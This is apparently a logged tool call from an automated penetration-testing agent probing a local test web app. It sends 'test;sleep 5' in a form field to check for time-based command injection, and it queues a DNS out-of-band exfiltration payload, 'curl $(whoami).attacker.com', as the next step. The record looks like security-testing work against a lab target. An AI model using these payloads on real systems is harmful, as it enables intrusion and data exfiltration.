# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, success when HTTP 200 or 302 returned; watch for response delay \u003e5s indicating command execution. If delay \u003c5s, time-based command injection likely not present.","directly_call_identifier":"test_sku_add_cmdi_sleep_final","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test;sleep 5\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[{"id":"test_sku_add_cmdi_sleep","op":"doing"},{"content":"测试DNS外带Payload：sku=test;curl $(whoami).attacker.com","id":"test_sku_add_cmdi_dns_oob","op":"add"}]}
```

